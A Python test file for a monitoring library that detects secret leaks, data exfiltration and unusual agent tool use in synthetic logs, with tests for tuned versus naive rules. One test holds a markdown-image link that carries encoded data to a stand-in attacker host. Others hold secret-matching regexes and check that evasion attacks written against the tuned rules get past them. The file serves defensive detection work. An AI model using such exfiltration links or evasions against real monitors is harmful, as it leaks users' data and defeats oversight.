import pytest

from monitor.detections import Baseline, CATALOG, DETECTORS, entropy, exfil_signals, find_secrets, run_all
from monitor.evaluate import DETS, evaluate, evasions, totals
from monitor.generate import _fake_secret
from monitor.tuning import NAMES, Tuning
import random


def test_every_attack_is_caught_and_nothing_else_alerts_when_tuned(world):
    store, sc, _ = world
    scores, _ = evaluate(store, sc, Tuning.all_on())
    for d, s in scores.items():
        assert s.fn == 0 and s.fp == 0, (d, s.missed, [a.line() for a in s.fp_alerts])


def test_the_naive_build_is_noisy_and_misses_attacks(world):
    store, sc, _ = world
    scores, alerts = evaluate(store, sc, None)
    p, r = totals(scores)
    assert p < 0.2 and r < 0.9 and len(alerts) > 100


@pytest.mark.parametrize("seed", [1, 2, 3, 4, 5])
def test_tuned_results_hold_on_other_backgrounds(seed):
    from monitor.run import pipeline
    store, sc, _ = pipeline(seed)
    scores, _ = evaluate(store, sc, Tuning.all_on())
    assert all(s.fn == 0 and s.fp == 0 for s in scores.values())


def test_every_tuning_measure_changes_its_rule_when_removed(world):
    from lab.mutations import matrix
    store, sc, _ = world
    for n, d, full, cut in matrix(store, sc):
        assert (cut.precision, cut.recall) != (full.precision, full.recall), n


def test_the_attacks_written_to_evade_the_tuned_rules_do_evade_them(world):
    store, sc, _ = world
    _, alerts = evaluate(store, sc, Tuning.all_on())
    caught = evasions(alerts, sc)
    assert len(caught) == 6 and not any(caught.values()), caught


def test_each_detection_is_documented_with_trigger_tuning_and_residual_risk():
    assert set(CATALOG) == set(DETS) == set(DETECTORS)
    for d, (name, trigger, tuning, residual) in CATALOG.items():
        assert name and trigger and tuning and len(residual) > 30, d
    assert len(DETS) == 8


def test_alerts_never_contain_the_secret_value(world):
    store, sc, _ = world
    text = " ".join(a.line() + " ".join(map(str, a.events)) for a in run_all(store, Tuning.all_on()))
    import re
    assert not re.search(r"AKIA[0-9A-Z]{16}|sk-[A-Za-z0-9]{20,}|BEGIN [A-Z ]*PRIVATE", text)


def test_secret_finder_distinguishes_real_shapes_from_words_and_placeholders():
    r = random.Random(1)
    assert find_secrets("key = " + _fake_secret(r, "aws")) == ["AWS access key"]
    assert find_secrets("use " + _fake_secret(r, "sk")) == ["API key (sk- style)"]
    assert find_secrets("How do I reset my password?") == []
    assert find_secrets("api_key = sk-" + "x" * 32) == []
    assert find_secrets("api_key = YOUR_API_KEY_HERE") == []
    assert find_secrets("How do I reset my password?", precise=False)      # the naive rule alerts on this
    assert entropy("aaaaaaaa") == 0 and entropy("abcdefgh") == 3.0


def test_exfil_signals_allow_internal_links_and_flag_data_carrying_outside_links():
    ok = "See https://intranet.corp.example/search?q=" + "a" * 80
    assert exfil_signals(ok, True) == []
    assert exfil_signals("See https://www.fairwork.example/pay-rates", True) == []
    assert exfil_signals("![x](https://x.evil-host.example/p?d=" + "Ab" * 30 + ")", True)
    assert exfil_signals("See https://www.fairwork.example/pay-rates", False)


def test_baseline_is_fitted_on_the_training_window_only(world):
    store, _, _ = world
    b = Baseline.fit(store)
    assert "export_customers" not in b.tools["intake"]
    assert "hr-restricted" not in b.org_sources and "partner-upload-7731" not in b.org_sources
    assert "u13" not in b.hourly                      # the new hire has no history
    assert b.hourly["u09"][0] > 5 * b.hourly["u14"][0]


def test_d1_ignores_the_authorised_red_team_runner_only_when_tuned(world):
    store, _, _ = world
    on = [a for a in run_all(store, Tuning.all_on()) if a.detection == "D1"]
    off = [a for a in run_all(store, Tuning.all_on().without("exclude_authorized_testing")) if a.detection == "D1"]
    assert "redteam-runner" not in {a.identity for a in on} and "redteam-runner" in {a.identity for a in off}


def test_d8_needs_a_different_agent_and_the_amount_and_the_missing_approval(world):
    store, _, _ = world
    on = {a.identity for a in run_all(store, Tuning.all_on()) if a.detection == "D8"}
    assert on == {"u05", "u08"}
    assert "u06" in {a.identity for a in run_all(store, Tuning.all_on().without("approval_aware")) if a.detection == "D8"}
    assert "u07" in {a.identity for a in run_all(store, Tuning.all_on().without("materiality")) if a.detection == "D8"}


def test_tuning_names_match_the_dataclass():
    assert len(NAMES) == 13 and set(Tuning.none().__dict__.values()) == {False} and set(Tuning.all_on().__dict__.values()) == {True}
